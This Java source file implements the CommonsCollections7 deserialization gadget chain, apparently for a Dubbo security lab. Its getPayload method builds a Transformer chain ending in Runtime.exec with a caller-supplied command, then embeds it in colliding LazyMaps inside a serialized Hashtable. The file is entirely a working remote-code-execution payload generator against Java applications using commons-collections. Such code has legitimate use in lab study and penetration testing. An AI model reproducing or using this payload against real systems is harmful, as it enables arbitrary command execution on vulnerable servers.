package org.dubbo.sec.lab.common.payload;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.LazyMap;

import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.Hashtable;
import java.util.Map;

/**
 * CC7: Hashtable.readObject() -> collision -> LazyMap.get() -> ChainedTransformer
 * Works on JDK 8. Uses Hashtable hash collision to trigger LazyMap.get().
 */
public class CommonsCollections7 implements GadgetChain {

    @Override
    public byte[] getPayload(String command) throws Exception {
        Transformer[] transformers = new Transformer[]{
            new ConstantTransformer(Runtime.class),
            new InvokerTransformer("getMethod",
                new Class[]{String.class, Class[].class},
                new Object[]{"getRuntime", new Class[0]}),
            new InvokerTransformer("invoke",
                new Class[]{Object.class, Object[].class},
                new Object[]{null, new Object[0]}),
            new InvokerTransformer("exec",
                new Class[]{String.class},
                new Object[]{command})
        };
        Transformer chain = new ChainedTransformer(transformers);

        Map innerMap1 = new HashMap();
        Map innerMap2 = new HashMap();

        Map lazyMap1 = LazyMap.decorate(innerMap1, chain);
        lazyMap1.put("yy", "value");
        Map lazyMap2 = LazyMap.decorate(innerMap2, chain);
        lazyMap2.put("zZ", "value");

        Hashtable<Object, Object> table = new Hashtable<>();
        table.put(lazyMap1, "val1");
        table.put(lazyMap2, "val2");

        lazyMap2.remove("yy");

        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(table);
        oos.close();
        return baos.toByteArray();
    }

    @Override
    public String getName() { return "CommonsCollections7"; }

    @Override
    public boolean isAvailable() {
        try {
            Class.forName("org.apache.commons.collections.functors.InvokerTransformer");
            Class.forName("org.apache.commons.collections.map.LazyMap");
            return true;
        } catch (ClassNotFoundException e) {
            return false;
        }
    }
}
